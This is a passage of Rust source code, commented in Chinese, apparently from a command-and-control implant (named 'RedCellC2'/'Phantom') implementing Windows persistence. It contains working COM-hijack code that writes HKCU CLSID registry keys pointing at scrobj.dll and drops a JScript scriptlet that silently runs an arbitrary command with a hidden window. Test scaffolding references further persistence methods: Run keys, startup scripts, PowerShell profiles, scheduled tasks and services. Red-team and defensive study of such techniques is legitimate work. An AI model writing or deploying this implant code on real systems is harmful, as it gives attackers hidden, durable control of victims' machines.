        }
    })();

    // SAFETY: scm 由 OpenSCManagerW 返回且非空，关闭后函数即返回。
    unsafe { CloseServiceHandle(scm) };
    result
}

#[cfg(not(windows))]
fn persist_service_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_service_stub(&paths.service_stub, op, command);
    }
    let _ = (op, command);
    Err("CommandPersist is only available on Windows builds".to_string())
}

// ─── COM 劫持持久化 ──────────────────────────────────────────────────────

pub(super) fn persist_com_hijack(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    match persist_com_hijack_impl(op, command) {
        Ok(message) => Ok(message),
        Err(message) => Err(format!("COM hijack persistence failed: {message}")),
    }
}

/// `.sct` 里嵌的是 JScript 字符串，反斜杠和双引号必须转义，否则脚本语法错误。
fn escape_js_string(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '\\' => out.push_str("\\\\"),
            '"' => out.push_str("\\\""),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            _ => out.push(ch),
        }
    }
    out
}

/// 生成 scriptlet XML：先自注册一个类 id，再用 WScript.Shell 拉起命令。
/// 这样 COM 劫持能复用系统自带 `scrobj.dll`，不需要额外编译 DLL。
fn com_scriptlet_contents(command: &str) -> String {
    let class_id = COM_SCRIPTLET_CLASS_ID.trim_start_matches('{').trim_end_matches('}');
    format!(
        "<?xml version=\"1.0\"?>\n\
<scriptlet>\n\
<registration description=\"RedCellC2\" progid=\"RedCellC2.Component\" version=\"1.00\" classid=\"{{{class_id}}}\">\n\
</registration>\n\
<script language=\"JScript\">\n\
var shell = new ActiveXObject(\"WScript.Shell\");\n\
shell.Run(\"{command}\", 0, false);\n\
</script>\n\
</scriptlet>\n",
        command = escape_js_string(command),
    )
}

/// 注册表里的 `ScriptletURL` 必须是 `file:///C:/...` 形式的 URL，不能直接塞 Windows 路径。
fn path_to_file_url(path: &Path) -> String {
    let text = path.to_string_lossy().replace('\\', "/");
    format!("file:///{}", text.trim_start_matches('/'))
}

/// 测试替身：只写 stub 记录 + 真写 `.sct` 到临时目录，绝不碰真实注册表。
#[cfg(any(test, not(windows)))]
fn persist_com_hijack_stub(
    stub_path: &Path,
    scriptlet_path: &Path,
    op: PhantomPersistOp,
    command: &str,
) -> Result<String, String> {
    match op {
        PhantomPersistOp::Install => {
            write_text_file(scriptlet_path, &com_scriptlet_contents(command))?;
            let record = format!(
                "CLSID={COM_HIJACK_CLSID}\n\
InprocServer32={SCROBJ_DLL_RELATIVE_PATH}\n\
ThreadingModel=Both\n\
ScriptletURL={}",
                path_to_file_url(scriptlet_path)
            );
            write_text_file(stub_path, &record)?;
            Ok(format!("COM hijack persistence installed (stub) at {}", stub_path.display()))
        }
        PhantomPersistOp::Remove => {
            let had_scriptlet = scriptlet_path.exists();
            if had_scriptlet {
                std::fs::remove_file(scriptlet_path)
                    .map_err(|e| format!("remove {}: {e}", scriptlet_path.display()))?;
            }
            if stub_path.exists() {
                std::fs::remove_file(stub_path)
                    .map_err(|e| format!("remove {}: {e}", stub_path.display()))?;
            }
            if had_scriptlet {
                Ok(format!("COM hijack persistence removed from {}", stub_path.display()))
            } else {
                Ok(format!("COM hijack persistence not found at {}", stub_path.display()))
            }
        }
    }
}

/// 写一个 `REG_SZ` 值；`value_name` 为 `None` 时写键的默认值。
#[cfg(windows)]
#[allow(unsafe_code)]
fn write_registry_string(
    root: windows_sys::Win32::System::Registry::HKEY,
    subkey: &str,
    value_name: Option<&str>,
    value: &str,
) -> Result<(), String> {
    use windows_sys::Win32::System::Registry::{
        HKEY, KEY_WRITE, REG_OPTION_NON_VOLATILE, REG_SZ, RegCloseKey, RegCreateKeyExW,
        RegSetValueExW,
    };

    let subkey_w: Vec<u16> = format!("{subkey}\0").encode_utf16().collect();
    let mut key: HKEY = core::ptr::null_mut();
    // SAFETY: subkey_w 是 NUL 结尾的 UTF-16；key 为输出句柄，失败时保持 null。
    let status = unsafe {
        RegCreateKeyExW(
            root,
            subkey_w.as_ptr(),
            0,
            core::ptr::null_mut(),
            REG_OPTION_NON_VOLATILE,
            KEY_WRITE,
            core::ptr::null(),
            &mut key,
            core::ptr::null_mut(),
        )
    };
    if status != 0 {
        return Err(format!("RegCreateKeyExW({subkey}) failed with {status}"));
    }

    // 默认值用空字符串表示（lpValueName 指向 "\0"），命名值用各自名字。
    let value_name_w: Vec<u16> = match value_name {
        Some(name) => format!("{name}\0").encode_utf16().collect(),
        None => vec![0u16],
    };
    let data: Vec<u16> = value.encode_utf16().chain(std::iter::once(0)).collect();
    let byte_len = data
        .len()
        .checked_mul(2)
        .and_then(|bytes| u32::try_from(bytes).ok())
        .ok_or_else(|| "registry value too large".to_string())?;
    // SAFETY: key 有效；data 指向以 NUL 结尾的 UTF-16 缓冲，长度按字节给出。
    let status = unsafe {
        RegSetValueExW(key, value_name_w.as_ptr(), 0, REG_SZ, data.as_ptr().cast(), byte_len)
    };
    // SAFETY: key 用完即关。
    unsafe { RegCloseKey(key) };
    if status == 0 { Ok(()) } else { Err(format!("RegSetValueExW({subkey}) failed with {status}")) }
}

/// 递归删除注册表子树；返回 `false` 表示本来就不存在（幂等卸载）。
#[cfg(windows)]
#[allow(unsafe_code)]
fn remove_registry_tree(
    root: windows_sys::Win32::System::Registry::HKEY,
    subkey: &str,
) -> Result<bool, String> {
    use windows_sys::Win32::Foundation::ERROR_FILE_NOT_FOUND;
    use windows_sys::Win32::System::Registry::RegDeleteTreeW;

    let subkey_w: Vec<u16> = format!("{subkey}\0").encode_utf16().collect();
    // SAFETY: subkey_w 是 NUL 结尾的 UTF-16，root 是调用方传入的合法 HKEY。
    let status = unsafe { RegDeleteTreeW(root, subkey_w.as_ptr()) };
    if status == 0 {
        Ok(true)
    } else if status == ERROR_FILE_NOT_FOUND {
        Ok(false)
    } else {
        Err(format!("RegDeleteTreeW({subkey}) failed with {status}"))
    }
}

#[cfg(windows)]
fn persist_com_hijack_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_com_hijack_stub(&paths.com_hijack_stub, &paths.com_scriptlet, op, command);
    }

    use windows_sys::Win32::System::Registry::HKEY_CURRENT_USER;

    let paths = persist_paths()?;
    let clsid_key = format!("Software\\Classes\\CLSID\\{COM_HIJACK_CLSID}");

    match op {
        PhantomPersistOp::Install => {
            write_text_file(&paths.com_scriptlet, &com_scriptlet_contents(command))?;

            // InprocServer32 指向系统自带的 scriptlet 宿主，ThreadingModel=Both 让 Explorer
            // 在任意套间都能实例化；真正的命令写在 .sct 里，因此不必编译 DLL。
            let inproc_key = format!("{clsid_key}\\InprocServer32");
            let system_root =
                std::env::var("SystemRoot").unwrap_or_else(|_| "C:\\Windows".to_string());
            let scrobj_dll = format!("{system_root}\\{SCROBJ_DLL_RELATIVE_PATH}");
            write_registry_string(HKEY_CURRENT_USER, &inproc_key, None, &scrobj_dll)?;
            write_registry_string(HKEY_CURRENT_USER, &inproc_key, Some("ThreadingModel"), "Both")?;
            write_registry_string(
                HKEY_CURRENT_USER,
                &clsid_key,
                Some("ScriptletURL"),
                &path_to_file_url(&paths.com_scriptlet),
            )?;

            Ok(format!(
                "COM hijack persistence installed at HKCU\\{clsid_key} -> {}",
                paths.com_scriptlet.display()
            ))
        }
        PhantomPersistOp::Remove => {
            let removed = remove_registry_tree(HKEY_CURRENT_USER, &clsid_key)?;
            let had_scriptlet = paths.com_scriptlet.exists();
            if had_scriptlet {
                std::fs::remove_file(&paths.com_scriptlet)
                    .map_err(|e| format!("remove {}: {e}", paths.com_scriptlet.display()))?;
            }
            if removed || had_scriptlet {
                Ok(format!("COM hijack persistence removed from HKCU\\{clsid_key}"))
            } else {
                Ok(format!("COM hijack persistence not found at HKCU\\{clsid_key}"))
            }
        }
    }
}

#[cfg(not(windows))]
fn persist_com_hijack_impl(op: PhantomPersistOp, command: &str) -> Result<String, String> {
    #[cfg(test)]
    if let Some(paths) = test_persist_paths_override() {
        return persist_com_hijack_stub(&paths.com_hijack_stub, &paths.com_scriptlet, op, command);
    }
    let _ = (op, command);
    Err("CommandPersist is only available on Windows builds".to_string())
}

#[cfg(test)]
#[derive(Clone, Debug)]
pub(super) struct TestPersistPaths {
    paths: PersistPaths,
}

#[cfg(test)]
static TEST_PERSIST_PATHS: std::sync::OnceLock<std::sync::Mutex<Option<TestPersistPaths>>> =
    std::sync::OnceLock::new();

#[cfg(test)]
static TEST_PERSIST_LOCK: std::sync::OnceLock<std::sync::Mutex<()>> = std::sync::OnceLock::new();

#[cfg(test)]
fn test_persist_paths_override() -> Option<PersistPaths> {
    TEST_PERSIST_PATHS
        .get_or_init(|| std::sync::Mutex::new(None))
        .lock()
        .expect("test persist paths mutex poisoned")
        .as_ref()
        .map(|value| value.paths.clone())
}

#[cfg(test)]
pub(super) struct TestPersistGuard {
    _lock: std::sync::MutexGuard<'static, ()>,
}

#[cfg(test)]
impl TestPersistGuard {
    pub(super) fn install(base: &Path) -> Self {
        let lock = TEST_PERSIST_LOCK
            .get_or_init(|| std::sync::Mutex::new(()))
            .lock()
            .expect("test persist lock poisoned");
        let paths = PersistPaths {
            registry_run_value: base.join("registry").join(SPECTER_RUN_VALUE_NAME),
            startup_script: base.join("startup").join(SPECTER_STARTUP_FILE_NAME),
            powershell_profile: base.join("powershell").join("Microsoft.PowerShell_profile.ps1"),
            com_scriptlet: base.join("com").join(SPECTER_COM_SCRIPTLET_FILE_NAME),
            scheduled_task_stub: base.join("schtasks.stub"),
            service_stub: base.join("service.stub"),
            com_hijack_stub: base.join("com_hijack.stub"),
        };
        *TEST_PERSIST_PATHS
            .get_or_init(|| std::sync::Mutex::new(None))
            .lock()
            .expect("test persist paths mutex poisoned") = Some(TestPersistPaths { paths });
        Self { _lock: lock }
    }
}

#[cfg(test)]
impl Drop for TestPersistGuard {
    fn drop(&mut self) {
        *TEST_PERSIST_PATHS
            .get_or_init(|| std::sync::Mutex::new(None))
            .lock()
            .expect("test persist paths mutex poisoned") = None;
    }
}
